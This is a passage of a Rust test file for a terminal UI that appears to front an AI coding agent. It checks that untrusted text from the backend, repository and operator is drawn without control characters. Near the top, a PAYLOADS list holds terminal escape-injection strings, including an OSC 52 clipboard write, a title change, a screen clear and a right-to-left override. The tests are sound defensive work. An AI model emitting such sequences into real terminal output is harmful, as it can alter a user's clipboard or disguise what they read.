// SPDX-License-Identifier: Apache-2.0
// Copyright (c) Viacheslav Shynkarenko

//! What the backend, the repository and the operator put on screen never
//! reaches the terminal as anything but text.
//!
//! Every place content is drawn is given each payload below, and the frame is
//! handed to a real crossterm backend writing to memory, as `Terminal::draw`
//! would: the bytes that come out must hold no control character, no escape
//! sequence of the content's own and no character that reorders the text
//! around it — a right-to-left override in a session's title would otherwise
//! reverse what the operator reads after it.

#![allow(
    clippy::expect_used,
    reason = "test helpers: a failed expectation is the test failing"
)]

mod common;

use common::{hunk, running_session, sharp_picture};
use niobe_core::event::{AgentId, Event, SlashCommand, ToolOutcome};
use niobe_core::{Action, Proposal};
use niobe_tui::app::{App, Repo, WorkingFile};
use niobe_tui::shell::Ran;
use niobe_tui::ui;
use ratatui::Terminal;
use ratatui::backend::{Backend, CrosstermBackend, TestBackend};
use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};

const PAYLOADS: &[(&str, &str)] = &[
    ("osc52", "\x1b]52;c;ZXZpbA==\x07"),
    ("title", "\x1b]0;PWNED\x07"),
    ("clear", "\x1b[2J"),
    ("altscreen", "\x1b[?1049l"),
    ("cr", "A\rB"),
    ("bs", "A\x08B"),
    ("del", "A\x7fB"),
    ("rlo", "A\u{202e}B"),
    ("alm", "A\u{61c}B"),
    ("c1csi", "A\u{9b}31mB"),
    ("vt", "A\x0bB"),
    ("ff", "A\x0cB"),
    ("tab", "A\tB"),
    ("nul", "A\0B"),
    ("lsep", "A\u{2028}B"),
    ("psep", "A\u{2029}B"),
];

fn is_dangerous(c: char) -> bool {
    (c.is_control() || matches!(c, '\u{2028}' | '\u{2029}')) && c != '\n'
        || matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' | '\u{200e}' | '\u{200f}' | '\u{61c}')
}

/// Draws into a test buffer, then hands exactly those cells to a crossterm
/// backend writing to memory, as `Terminal::draw` would.
fn bytes_out(app: &mut App, w: u16, h: u16) -> (Vec<String>, Vec<u8>) {
    let mut terminal =
        Terminal::new(TestBackend::new(w, h)).expect("drawing into memory cannot fail");
    terminal
        .draw(|f| ui::draw(f, app))
        .expect("drawing into memory cannot fail");
    let buffer = terminal.backend().buffer().clone();
    let mut bad = Vec::new();
    for y in 0..h {
        for x in 0..w {
            let sym = buffer[(x, y)].symbol();
            if sym.chars().any(is_dangerous) {
                bad.push(format!("({x},{y}) {sym:?}"));
            }
        }
    }
    let sink = Sink::default();
    let mut out = CrosstermBackend::new(sink.clone());
    let cells: Vec<(u16, u16, &ratatui::buffer::Cell)> = (0..h)
        .flat_map(|y| (0..w).map(move |x| (x, y)))
        .map(|(x, y)| (x, y, &buffer[(x, y)]))
        .collect();
    out.draw(cells.into_iter())
        .expect("drawing into memory cannot fail");
    Backend::flush(&mut out).expect("drawing into memory cannot fail");
    let bytes = sink.0.borrow().clone();
    (bad, bytes)
}

#[derive(Clone, Default)]
struct Sink(std::rc::Rc<std::cell::RefCell<Vec<u8>>>);
impl std::io::Write for Sink {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        self.0.borrow_mut().extend_from_slice(b);
        Ok(b.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

fn byte_findings(bytes: &[u8]) -> Vec<String> {
    let mut found = Vec::new();
    let s = String::from_utf8_lossy(bytes);
    for (i, c) in s.char_indices() {
        if c == '\x1b' {
            let next = s[i + 1..].chars().next();
            if next != Some('[') {
                found.push(format!("ESC followed by {next:?}"));
            } else if s[i..].starts_with("\x1b[2J") || s[i..].starts_with("\x1b[?1049") {
                found.push(format!("ESC seq {:?}", &s[i..(i + 8).min(s.len())]));
            }
        } else if is_dangerous(c) {
            found.push(format!("raw {c:?}"));
        }
    }
    found.sort();
    found.dedup();
    found
}

fn check(site: &str, mut build: impl FnMut(&str) -> App) -> Vec<String> {
    let mut report = Vec::new();
    for (name, payload) in PAYLOADS {
        let mut app = build(payload);
        let (cells, bytes) = bytes_out(&mut app, 200, 60);
        let wire = byte_findings(&bytes);
        if !cells.is_empty() || !wire.is_empty() {
            report.push(format!(
                "{site}/{name}: cells={:?} wire={:?}",
                &cells[..cells.len().min(3)],
                wire
            ));
        }
    }
    report
}

fn key(code: KeyCode) -> KeyEvent {
    KeyEvent::new(code, KeyModifiers::NONE)
}

fn typed(app: &mut App, text: &str) {
    for c in text.chars() {
        app.on_key(key(KeyCode::Char(c)));
    }
}

fn with(events: Vec<Event>) -> App {
    let mut app = running_session();
    for e in &events {
        app.apply(e);
    }
    app
}

#[test]
fn no_content_puts_a_control_or_a_direction_mark_on_the_terminal() {
    let mut all = Vec::new();
    all.extend(check("assistant", |p| {
        with(vec![Event::AssistantMessage {
            text: format!("hello {p} world"),
            agent: None,
        }])
    }));
    all.extend(check("assistant-code", |p| {
        with(vec![Event::AssistantMessage {
            text: format!("```\ncode {p} here\n```\n`inline {p}`"),
            agent: None,
        }])
    }));
    all.extend(check("assistant-code-highlighted", |p| {
        with(vec![Event::AssistantMessage {
            text: format!("```rust\nfn {p}() {{ \"{p}\" }} // {p}\n/* {p}\n{p} */\n```"),
            agent: None,
        }])
    }));
    all.extend(check("delta", |p| {
        with(vec![Event::AssistantDelta {
            text: format!("stream {p} x"),
        }])
    }));
    all.extend(check("user", |p| {
        with(vec![Event::UserMessage {
            text: format!("user {p} x"),
        }])
    }));
    all.extend(check("tool-start", |p| {
        with(vec![Event::ToolCallStart {
            id: "q1".into(),
            name: format!("Bash{p}"),
            input: format!("echo {p}"),
            summary: Some(format!("echo {p}")),
            agent: None,
            touches: Vec::new(),
        }])
    }));
    all.extend(check("tool-end", |p| {
        with(vec![
            Event::ToolCallStart {
                id: "q1".into(),
                name: "Bash".into(),
                input: format!("echo {p}"),
                summary: Some(format!("echo {p}")),
                agent: None,
                touches: Vec::new(),
            },
            Event::ToolCallEnd {
                id: "q1".into(),
                name: "Bash".into(),
                input: format!("echo {p}"),
                output: format!("out {p}"),
                bytes: 10,
                outcome: ToolOutcome::Failed,
                summary: Some(format!("echo {p}")),
                exit_code: Some(1),
                error: Some(format!("err {p}")),
                command: None,
                untrimmed: None,
                decided: None,
                images: Vec::new(),
            },
        ])
    }));
    all.extend(check("filechange", |p| {
        with(vec![Event::FileChange {
            path: format!("src/{p}.rs"),
            added: Some(1),
            removed: Some(1),
            hunks: vec![hunk(1, 1, &[&format!("-old {p}"), &format!("+new {p}")])],
            scope: niobe_core::event::ChangeScope::Project,
        }])
    }));
    all.extend(check("operator-edit", |p| {
        with(vec![Event::OperatorEdit {
            path: format!("src/{p}.rs"),
            added: Some(1),
            removed: None,
            hunks: Vec::new(),
        }])
    }));
    all.extend(check("permission", |p| {
        with(vec![Event::PermissionRequest {
            id: "perm".into(),
            tool: format!("Bash{p}"),
            input: format!("{{\"command\":\"{p}\"}}"),
            target: Some(format!("rm {p}")),
            proposal: None,
            reason: Some(format!("why {p}")),
            agent: None,
            no_standing_answer: false,
        }])
    }));
    /// What a proposal does, built around a payload.
    type Proposing = fn(&str) -> Action;
    let actions: [(&str, Proposing); 6] = [
        ("proposed-edit", |p: &str| Action::Replace {
            path: format!("src/{p}.rs"),
            old: format!("old {p}\nkept"),
            new: format!("new {p}\nkept"),
            every: true,
        }),
        ("proposed-write", |p: &str| Action::Write {
            path: format!("src/{p}.rs"),
            content: format!("line {p}\n{p}"),
            existed: Some(true),
        }),
        ("proposed-command", |p: &str| Action::Command {
            command: format!("echo {p}"),
        }),
        ("proposed-plan", |p: &str| Action::Plan {
            plan: format!("# {p}\n\n1. **{p}**\n2. `{p}`"),
        }),
        ("proposed-questions", |p: &str| Action::Questions {
            questions: vec![niobe_core::Question {
                header: Some(format!("filed {p}")),
                text: format!("asked {p}?"),
                options: vec![
                    niobe_core::Choice {
                        label: format!("label {p}"),
                        description: Some(format!("means {p}")),
                        preview: Some(format!("drawn {p}")),
                    },
                    niobe_core::Choice {
                        label: p.to_owned(),
                        description: None,
                        preview: None,
                    },
                ],
                multiple: true,
            }],
        }),
        ("proposed-skill", |p: &str| Action::Skill {
            name: format!("skill-{p}"),
            asked: format!("for {p}"),
            about: Some(format!("what {p} is\nwhen {p}")),
        }),
    ];
    for (name, action) in actions {
        all.extend(check(name, |p| {
            with(vec![Event::PermissionRequest {
                id: "perm".into(),
                tool: "Edit".to_owned(),
                input: serde_json::json!({ "description": p, "file_path": p }).to_string(),
                target: Some(format!("src/{p}.rs")),
                proposal: Some(Proposal::new(action(p), ["file_path"])),
                reason: None,
                agent: None,
                no_standing_answer: false,
            }])
        }));
    }
    all.extend(check("agent", |p| {
        with(vec![
            Event::AgentSpawn {
                id: AgentId::from("qa"),
                parent: None,
                kind: None,
                label: format!("agent {p}"),
            },
            Event::AgentProgress {
                id: AgentId::from("qa"),
                model: Some(format!("model{p}")),
                context_tokens: Some(1),
                latest: Some(format!("latest {p}")),
            },
        ])
    }));
    all.extend(check("what an agent says it is on", |p| {
        with(vec![
            Event::AgentSpawn {
                id: AgentId::from("qa"),
                parent: None,
                kind: None,
                label: format!("agent {p}"),
            },
            Event::Narration {
                text: format!("first {p}\nnewest {p}"),
                agent: Some(AgentId::from("qa")),
            },
        ])
    }));
    all.extend(check("message to an agent", |p| {
        let mut app = with(vec![
            Event::AgentSpawn {
                id: AgentId::from("qa"),
                parent: None,
                kind: Some(format!("kind {p}")),
                label: format!("agent {p}"),
            },
            Event::ToolCallStart {
                id: "message".into(),
                name: "SendMessage".into(),
                input: "{}".into(),
                summary: Some(format!("words {p}")),
                agent: None,
                touches: Vec::new(),
            },
            Event::Addressed {
                call: "message".into(),
                agent: AgentId::from("qa"),
            },
        ]);
        app.show_every_call();
        app
    }));
    all.extend(check("agent ended", |p| {
        with(vec![
            Event::AgentSpawn {
                id: AgentId::from("qa"),
                parent: None,
                kind: Some(format!("kind {p}")),
                label: format!("agent {p}"),
            },
            Event::AgentExit {
                id: AgentId::from("qa"),
                outcome: niobe_core::event::AgentOutcome::Failed,
            },
        ])
    }));
    all.extend(check("title", |p| {
        with(vec![Event::Titled {
            title: format!("title {p}"),
        }])
    }));
    all.extend(check("goal condition", |p| {
        with(vec![Event::Goal {
            report: niobe_core::GoalReport::Set {
                condition: format!("goal {p}"),
            },
        }])
    }));
    all.extend(check("goal check", |p| {
        with(vec![
            Event::Goal {
                report: niobe_core::GoalReport::Set {
                    condition: "tests pass".to_owned(),
                },
            },
            Event::Goal {
                report: niobe_core::GoalReport::NotMet {
                    reason: format!("reason {p}"),
                },
            },
        ])
    }));
    all.extend(check("goal met", |p| {
        with(vec![
            Event::Goal {
                report: niobe_core::GoalReport::Set {
                    condition: format!("goal {p}"),
                },
            },
            Event::Goal {
                report: niobe_core::GoalReport::Met {
                    reason: Some(format!("reason {p}")),
                },
            },
        ])
    }));
    all.extend(check("notice", |p| {
        with(vec![Event::Notice {
            message: format!("notice {p}"),
        }])
    }));
    // An end that does not say it failed is drawn only with every call.
    all.extend(check("background command ended", |p| {
        let mut app = with(vec![Event::BackgroundCommandEnded {
            id: "bg".into(),
            ended: Some(niobe_core::event::CommandEnded {
                command: format!("command {p}"),
                how: niobe_core::event::CommandEnd::Unread {
                    status: Some(format!("status {p}")),
                },
                exit_code: Some(1),
            }),
        }]);
        app.show_every_call();
        app
    }));
    all.extend(check("error", |p| {
        with(vec![Event::Error {
            message: format!("error {p}"),
            fatal: false,
        }])
    }));
    all.extend(check("signed out", |p| {
        with(vec![Event::SignInNeeded {
            message: format!("sign in {p}"),
        }])
    }));
    all.extend(check("repo", |p| {
        let mut app = App::new(Repo {
            listing: None,
            worked: None,
            name: format!("repo{p}"),
            branch: Some(format!("br{p}")),
            read: true,
            ahead: None,
            behind: None,
            working: vec![WorkingFile {
                path: format!("wf{p}.rs"),
                was: None,
                added: Some(1),
                removed: Some(1),
                new: false,
            }],
            files: vec![],
            head: None,
            commits: vec![
                niobe_tui::app::Commit {
                    id: format!("ab{p}"),
                    hash: format!("ab{p}"),
                    subject: format!("feat: commit {p} made"),
                    at: None,
                    standing: niobe_tui::app::Standing::Local,
                },
                niobe_tui::app::Commit {
                    id: format!("cd{p}"),
                    hash: format!("cd{p}"),
                    subject: format!("feat: commit {p} merged"),
                    at: None,
                    standing: niobe_tui::app::Standing::Merged,
                },
            ],
            merged_into: Some(format!("origin/{p}")),
            pulls: niobe_tui::app::PullRequests::Read(vec![niobe_tui::app::PullRequest {
                number: 7,
                state: niobe_tui::app::PullState::Open,
                title: format!("pull {p} titled"),
            }]),
        });
        app.apply(&Event::UserMessage { text: "hi".into() });
        app
    }));
    all.extend(check("pull requests failed", |p| {
        App::new(Repo {
            read: true,
            branch: Some("main".into()),
            pulls: niobe_tui::app::PullRequests::Failed(format!("gh said {p}")),
            ..Repo::default()
        })
    }));
    all.extend(check("working tree file", |p| {
        App::new(Repo {
            read: true,
            working: vec![WorkingFile {
                path: format!("fmt{p}.rs"),
                was: None,
                added: Some(1),
                removed: Some(0),
                new: false,
            }],
            ..Repo::default()
        })
    }));
    all.extend(check("mention", |p| {
        let mut app = App::new(Repo {
            name: "r".into(),
            files: vec![format!("src/a{p}.rs"), "src/ab.rs".into()],
            ..Repo::default()
        });
        typed(&mut app, "look @a");
        app
    }));
    all.extend(check("slash", |p| {
        let mut app = with(vec![Event::Commands {
            commands: vec![SlashCommand {
                name: format!("rev{p}"),
                description: format!("desc {p}"),
                argument_hint: Some(format!("[{p}]")),
                mid_prompt: false,
            }],
        }]);
        typed(&mut app, "//re");
        app
    }));
    all.extend(check("bang", |p| {
        let mut app = running_session().runs_commands();
        typed(&mut app, "!echo hi");
        app.on_key(key(KeyCode::Enter));
        let cmds = app.take_commands();
        let (id, _) = cmds.first().expect("a command was queued").clone();
        app.ran(Ran {
            id,
            output: format!("line1 {p} line2\n"),
            bytes: 20,
            whole: true,
            exit_code: Some(1),
            error: Some(format!("sig {p}")),
        });
        app
    }));
    all.extend(check("bang-printing", |p| {
        let mut app = running_session().runs_commands();
        typed(&mut app, "!claude auth login");
        app.on_key(key(KeyCode::Enter));
        let cmds = app.take_commands();
        let (id, _) = cmds.first().expect("a command was queued").clone();
        let output = format!("Visit {p}\rspin {p}\nhttps://x.test/{p}\n");
        app.printing(niobe_tui::shell::Printing {
            id,
            bytes: output.len() as u64,
            output,
        });
        app
    }));
    all.extend(check("meta", |p| {
        with(vec![Event::SessionMeta(niobe_core::event::SessionMeta {
            backend: niobe_core::event::Backend::Claude,
            profile: format!("prof{p}"),
            model: Some(format!("model{p}")),
            backend_session: None,
        })])
    }));
    all.extend(check("composer", |p| {
        let mut app = running_session();
        typed(&mut app, &format!("typed {p} x"));
        app
    }));
    all.extend(check("find", |p| {
        let mut app = running_session();
        app.on_key(KeyEvent::new(KeyCode::Char('f'), KeyModifiers::CONTROL));
        typed(&mut app, &format!("q{p}"));
        app
    }));
    all.extend(check("repo-title-empty", |p| {
        App::new(Repo {
            name: format!("repo{p}"),
            branch: Some(format!("br{p}")),
            ..Repo::default()
        })
    }));
    all.extend(check("not-sent", |p| {
        let mut app = running_session();
        app.not_sent(&format!("go {p}"), &format!("boom {p}"));
        app
    }));
    // A picture is drawn as colours on cells of its own, in 24-bit colour,
    // under a call whose path is the payload, or as cells the terminal
    // fills, which hold marks and no control.
    for drawing in [niobe_tui::Drawing::Halves, niobe_tui::Drawing::Pixels] {
        all.extend(check("tool-end-picture", |p| {
            let mut app = running_session()
                .with_pictures(drawing)
                .with_depth(niobe_tui::theme::Depth::TrueColour)
                .with_theme(niobe_tui::theme::cyber());
            let input = serde_json::json!({ "file_path": format!("/repo/{p}.png") }).to_string();
            app.apply(&Event::ToolCallStart {
                id: "q1".into(),
                name: "Read".into(),
                input: input.clone(),
                summary: Some(format!("/repo/{p}.png")),
                agent: None,
                touches: Vec::new(),
            });
            app.apply(&Event::ToolCallEnd {
                id: "q1".into(),
                name: "Read".into(),
                input,
                output: String::new(),
                bytes: 8,
                outcome: ToolOutcome::Ok,
                summary: Some(format!("/repo/{p}.png")),
                exit_code: None,
                error: None,
                command: None,
                untrimmed: None,
                decided: None,
                images: vec![sharp_picture()],
            });
            app
        }));
        // The same above the prompt, beside the payload typed there, while
        // another image at a path holding it is read.
        all.extend(check("image-preview", |p| {
            let mut app = running_session()
                .with_pictures(drawing)
                .with_depth(niobe_tui::theme::Depth::TrueColour)
                .with_theme(niobe_tui::theme::cyber());
            app.on_paste(&format!("look {p} "));
            app.fetched(niobe_tui::images::Fetched {
                source: niobe_tui::images::Source::Clipboard,
                image: Ok(common::sharp_image()),
            });
            app.on_paste(&format!("/tmp/{p}.png"));
            app
        }));
    }
    assert!(all.is_empty(), "{all:#?}");
}

/// A shell attached to a backend that listed the command `name`, as the
/// views behind a backend's command are only offered where it did.
fn attached_offering(name: &str) -> App {
    let mut app = running_session().attached();
    app.apply(&Event::Commands {
        commands: vec![SlashCommand {
            name: name.to_owned(),
            description: String::new(),
            argument_hint: None,
            mid_prompt: false,
        }],
    });
    app
}

fn mcp_server(p: &str) -> niobe_core::event::McpServer {
    niobe_core::event::McpServer {
        name: format!("srv{p}"),
        status: niobe_core::event::McpStatus::Failed,
        source: Some(format!("src{p}")),
        tools: vec![format!("tool{p}"), format!("other{p}")],
        scope: Some(format!("scope{p}")),
        error: Some(format!("error {p}")),
        endpoint: Some(format!("stdio · run{p}")),
        reports_as: Some(format!("reports{p} 1.0")),
    }
}

fn memory_file(p: &str) -> niobe_tui::MemoryFile {
    niobe_tui::MemoryFile {
        scope: niobe_tui::memory::Scope::Imported,
        path: format!("notes/{p}.md"),
        named: format!("notes/{p}.md"),
        depth: 1,
        text: Some(format!("first {p} line\nsecond {p} line\n")),
        bytes: Some(30),
        note: Some(format!("note {p}")),
        editable: Some(format!("notes/{p}.md")),
    }
}

fn mcp_list(p: &str) -> App {
    let mut app = attached_offering("mcp");
    app.apply(&Event::McpServers {
        servers: vec![mcp_server(p)],
    });
    app.on_key(key(KeyCode::F(7)));
    app
}

fn mcp_detail(p: &str) -> App {
    let mut app = mcp_list(p);
    app.on_key(key(KeyCode::Enter));
    app
}

fn memory_list(p: &str) -> App {
    let mut app = running_session();
    app.on_key(key(KeyCode::F(8)));
    assert!(app.take_memory_request(), "F8 asked for no read");
    app.set_memory(vec![memory_file(p)]);
    app
}

fn memory_reading(p: &str) -> App {
    let mut app = memory_list(p);
    app.on_key(key(KeyCode::Enter));
    app
}

/// An agent in a process of its own, whose command line any program the
/// agent's work starts can word as it likes.
fn separate_agent(p: &str) -> App {
    let mut app = running_session();
    app.set_agent_processes(&[niobe_core::resources::AgentProcess {
        pid: 411,
        program: "claude".to_owned(),
        task: Some(format!("Play {p}")),
        model: Some(p.to_owned()),
        since: std::time::UNIX_EPOCH,
    }]);
    app
}

/// What the Activity pane lists as at work: a sub-agent spawned to do the
/// payload, and a command in the background the backend reads as it.
fn at_work(p: &str) -> App {
    let mut app = running_session();
    app.apply(&Event::AgentSpawn {
        id: AgentId::new("payload-agent"),
        parent: None,
        kind: None,
        label: format!("Map {p}"),
    });
    app.apply(&Event::ToolCallStart {
        id: "payload-shell".into(),
        name: "Bash".into(),
        input: "{}".into(),
        summary: Some(format!("tail {p}")),
        agent: None,
        touches: Vec::new(),
    });
    app.apply(&Event::ToolCallEnd {
        id: "payload-shell".into(),
        name: "Bash".into(),
        input: "{}".into(),
        output: String::new(),
        bytes: 0,
        outcome: ToolOutcome::Ok,
        summary: None,
        exit_code: None,
        error: None,
        command: None,
        untrimmed: None,
        decided: None,
        images: Vec::new(),
    });
    app.apply(&Event::BackgroundCommandStarted {
        id: "payload-shell".into(),
    });
    app
}

/// What every request of a fresh conversation carries, opened with `b`: its
/// parts are named and its memory files found by the CLI, in whatever bytes.
fn base_context_page(p: &str) -> App {
    use niobe_core::event::{BaseContext, ContextFile, ContextPart};

    let mut app = with(vec![Event::BaseContext(BaseContext {
        total: 70,
        parts: vec![ContextPart {
            name: format!("part{p}"),
            tokens: 30,
        }],
        files: vec![ContextFile {
            path: format!("notes{p}.md"),
            scope: Some(format!("scope{p}")),
            tokens: 40,
        }],
    })]);
    app.perform(niobe_tui::menu::Action::BaseContext);
    app
}

/// A side question's answer, opened again with `/btw`: the question is the
/// operator's and the answer the CLI's, in whatever bytes.
fn side_answer(p: &str) -> App {
    let mut app = with(vec![Event::SideAnswered {
        question: format!("why{p}"),
        answer: niobe_core::event::SideAnswer::Said(format!("because{p}\nand{p}")),
    }]);
    typed(&mut app, "/btw");
    app.on_key(key(KeyCode::Enter));
    app
}

/// What the operator asked about a question put to them, and was told,
/// drawn in the question's frame: the answer is the backend's.
fn question_clarified(p: &str) -> App {
    let question = niobe_core::Question {
        header: None,
        text: "Ship it?".to_owned(),
        options: vec![niobe_core::Choice {
            label: "Yes".to_owned(),
            description: None,
            preview: None,
        }],
        multiple: false,
    };
    let mut app = with(vec![Event::PermissionRequest {
        id: "q1".into(),
        tool: "AskUserQuestion".to_owned(),
        input: "{}".to_owned(),
        target: None,
        proposal: Some(Proposal::new(
            Action::Questions {
                questions: vec![question.clone()],
            },
            ["questions"],
        )),
        reason: None,
        agent: None,
        no_standing_answer: false,
    }])
    .attached();
    let words = format!("why{p}");
    app.on_key(key(KeyCode::Char('?')));
    app.on_paste(&words);
    app.on_key(key(KeyCode::Enter));
    app.apply(&Event::SideAnswered {
        question: niobe_core::clarifying(&question, &words),
        answer: niobe_core::event::SideAnswer::Said(format!("because{p}\nand{p}")),
    });
    app
}

/// A side question the CLI had no answer for, in the words it said why.
fn side_unanswered(p: &str) -> App {
    let mut app = with(vec![Event::SideAnswered {
        question: format!("why{p}"),
        answer: niobe_core::event::SideAnswer::Unanswered(format!("busy{p}")),
    }]);
    typed(&mut app, "/btw");
    app.on_key(key(KeyCode::Enter));
    app
}

/// Questions a reply asked, listed with the one under the cursor whole.
fn questions_asked(p: &str) -> App {
    let mut app = with(vec![
        Event::AssistantMessage {
            text: format!("QUESTION: which{p} port?\nQUESTION: ship{p} today?"),
            agent: None,
        },
        Event::TurnEnded,
    ]);
    typed(&mut app, "/questions");
    app.on_key(key(KeyCode::Enter));
    app
}

/// The rule above the composer saying questions asked in replies wait.
fn questions_rule(p: &str) -> App {
    with(vec![
        Event::AssistantMessage {
            text: format!("QUESTION: which{p} port?\nQUESTION: ship{p} today?"),
            agent: None,
        },
        Event::TurnEnded,
    ])
}

/// A question chosen from the list, quoted back in the prompt.
fn question_answered(p: &str) -> App {
    let mut app = questions_asked(p);
    app.on_key(key(KeyCode::Enter));
    app
}

fn overview_page(p: &str) -> App {
    let mut app = running_session();
    app.perform(niobe_tui::menu::Action::Overview);
    app.set_overview(&format!("# What has been built in {p}\n\n| {p} | 1 | 0 |"));
    app
}

/// A commit opened from the Changes pane and read whole: its message is the
/// repository's, whoever wrote it.
fn commit_dialog(p: &str) -> App {
    use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};

    let id = "ab".repeat(20);
    let mut app = App::new(niobe_tui::app::Repo {
        name: "niobe".into(),
        branch: Some("main".into()),
        read: true,
        commits: vec![niobe_tui::app::Commit {
            id: id.clone(),
            hash: "ababab".into(),
            subject: format!("feat: {p}"),
            at: None,
            standing: niobe_tui::app::Standing::Local,
        }],
        ..niobe_tui::app::Repo::default()
    });
    let key = |code| KeyEvent::new(code, KeyModifiers::NONE);
    common::screen(&mut app, 200, 60);
    app.on_key(key(KeyCode::Tab));
    for _ in 0..4 {
        if app.section_cursor(niobe_tui::app::Pane::Changes)
            == Some(niobe_tui::app::Section::Commit(id.clone()))
        {
            break;
        }
        app.on_key(key(KeyCode::Down));
        common::screen(&mut app, 200, 60);
    }
    app.on_key(key(KeyCode::Enter));
    let asked = app.take_commit_request().unwrap_or_default();
    let person = niobe_tui::app::Person {
        name: p.to_owned(),
        email: p.to_owned(),
    };
    app.set_commit(niobe_tui::app::ShownCommit {
        id: asked,
        read: Ok(niobe_tui::app::CommitRead {
            merged: vec![p.to_owned(), p.to_owned()],
            author: person.clone(),
            authored: p.to_owned(),
            committer: person,
            committed: p.to_owned(),
            message: format!("{p}: shipped {p}\n\n{p}"),
            files: vec![niobe_tui::app::WorkingFile {
                path: p.to_owned(),
                was: None,
                added: Some(1),
                removed: None,
                new: false,
            }],
            message_cut: None,
            files_cut: None,
        }),
    });
    app
}

/// A working-tree file opened from the Changes pane and its change read:
/// its path and its lines are whatever the file holds.
fn change_dialog(p: &str) -> App {
    use niobe_core::diff::{Hunk, Line};
    use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};

    let path = format!("{p}.rs");
    let mut app = App::new(niobe_tui::app::Repo {
        name: "niobe".into(),
        branch: Some("main".into()),
        read: true,
        working: vec![niobe_tui::app::WorkingFile {
            path: path.clone(),
            was: None,
            added: Some(1),
            removed: Some(1),
            new: false,
        }],
        ..niobe_tui::app::Repo::default()
    });
    let key = |code| KeyEvent::new(code, KeyModifiers::NONE);
    common::screen(&mut app, 200, 60);
    app.on_key(key(KeyCode::Tab));
    for _ in 0..4 {
        if app.section_cursor(niobe_tui::app::Pane::Changes)
            == Some(niobe_tui::app::Section::WorkingFile(path.as_str().into()))
        {
            break;
        }
        app.on_key(key(KeyCode::Down));
        common::screen(&mut app, 200, 60);
    }
    app.on_key(key(KeyCode::Enter));
    let asked = app
        .take_change_request()
        .map(|file| file.path)
        .unwrap_or_default();
    let hunk = Hunk::checked(
        1,
        2,
        1,
        2,
        vec![
            Line::Context(p.to_owned()),
            Line::Removed(format!("went {p}")),
            Line::Added(format!("came {p}")),
        ],
    );
    app.set_change(niobe_tui::app::ShownChange {
        path: asked,
        read: Ok(niobe_tui::app::ChangeRead::Lines {
            hunks: hunk.into_iter().collect(),
            cut: None,
        }),
    });
    app
}

fn refused_answer(p: &str) -> App {
    let mut app = with(vec![
        Event::ToolCallStart {
            id: "q1".into(),
            name: "Bash".into(),
            input: "{}".into(),
            summary: None,
            agent: None,
            touches: Vec::new(),
        },
        Event::PermissionRequest {
            id: "q1".into(),
            tool: "Bash".into(),
            input: "{}".into(),
            target: Some("ls".into()),
            proposal: None,
            reason: None,
            agent: None,
            no_standing_answer: false,
        },
        Event::PermissionResponse {
            id: "q1".into(),
            decision: niobe_core::event::PermissionDecision::Deny,
            message: Some(format!("not that {p} one")),
            answers: Vec::new(),
        },
    ]);
    app.on_key(KeyEvent::new(KeyCode::Char('t'), KeyModifiers::CONTROL));
    app
}

fn model_picker(p: &str) -> App {
    let mut app = attached_offering("model");
    app.apply(&Event::Models {
        models: vec![niobe_core::event::ModelOption {
            id: format!("id{p}"),
            name: Some(format!("name {p}")),
            description: Some(format!("desc {p}")),
            resolves_to: Some(format!("exact{p}")),
            auto_mode: None,
            effort_levels: None,
        }],
    });
    app.perform(niobe_tui::menu::Action::SwitchModel);
    app
}

/// What the backend said its settings and sign-in start the session on, as
/// the menu row names them: the model, the effort and the plan.
/// A turn ended and the backend's guess at the next prompt, which the empty
/// composer shows in its placeholder's place.
fn suggested(p: &str) -> App {
    with(vec![
        Event::UserMessage {
            text: "fix the bug".to_owned(),
        },
        Event::TurnEnded,
        Event::PromptSuggested {
            text: format!("run {p} now"),
        },
    ])
}

fn configured(p: &str) -> App {
    with(vec![
        Event::Account {
            plan: Some(format!("plan{p}")),
        },
        Event::ModelConfigured {
            model: format!("model{p}"),
            effort: Some(format!("level{p}")),
        },
    ])
}

fn proposal_open(action: fn(&str) -> Action, p: &str) -> App {
    let mut app = with(vec![Event::PermissionRequest {
        id: "perm".into(),
        tool: "Edit".to_owned(),
        input: serde_json::json!({ "description": p, "file_path": p }).to_string(),
        target: Some(format!("src/{p}.rs")),
        proposal: Some(Proposal::new(action(p), ["file_path"])),
        reason: None,
        agent: None,
        no_standing_answer: false,
    }]);
    app.on_key(KeyEvent::new(KeyCode::Char('t'), KeyModifiers::CONTROL));
    app
}

fn edit_open(p: &str) -> App {
    proposal_open(
        |p| Action::Replace {
            path: format!("src/{p}.rs"),
            old: format!("old {p}\nkept"),
            new: format!("new {p}\nkept"),
            every: false,
        },
        p,
    )
}

fn write_open(p: &str) -> App {
    proposal_open(
        |p| Action::Write {
            path: format!("src/{p}.rs"),
            content: format!("line {p}\n{p}"),
            existed: Some(false),
        },
        p,
    )
}

fn command_open(p: &str) -> App {
    proposal_open(
        |p| Action::Command {
            command: format!("echo {p}"),
        },
        p,
    )
}

/// The Logos view open on a level Logos answered: part names, kinds and the
/// level's own name are the code's and a clone's.
fn logos_on(level: Result<niobe_tui::logos::Level, String>) -> App {
    let mut app = running_session();
    app.perform(niobe_tui::menu::Action::Screen(
        niobe_tui::screen::Screen::Logos,
    ));
    app.logos_answered(niobe_tui::logos::Answer::Structure {
        at: Vec::new(),
        read: Err("not read here".to_owned()),
    });
    app.on_key(key(KeyCode::Char('f')));
    let _ = app.take_logos_asks();
    app.logos_answered(niobe_tui::logos::Answer::Level {
        at: None,
        read: level,
    });
    app
}

/// The Logos view on the structure, its detail open: a component's name, what
/// it is for and what it holds are a file's a clone brings.
fn logos_structure(p: &str) -> App {
    use niobe_tui::logos::{Answer, Boxes, Component, Drawing, Placed, Structure, Uses};
    let component = |name: &str| Component {
        name: format!("{name}{p}"),
        kind: format!("component{p}"),
        purpose: Some(format!("runs {p}")),
        label: vec![format!("{name}{p}"), format!("runs {p}")],
        holds: vec![format!("src/{name}{p}")],
        more_held: 0,
        part: None,
        files: 1,
        opens: true,
        tokens: 1,
        cache_read: 0,
        lines: Some(1),
    };
    let placed = |name: &str, column| Placed {
        part: format!("{name}{p}"),
        column,
        row: 0,
        width: 24,
        height: 4,
    };
    let mut app = running_session();
    app.perform(niobe_tui::menu::Action::Screen(
        niobe_tui::screen::Screen::Logos,
    ));
    app.logos_answered(Answer::Structure {
        at: Vec::new(),
        read: Ok(Structure {
            at: Vec::new(),
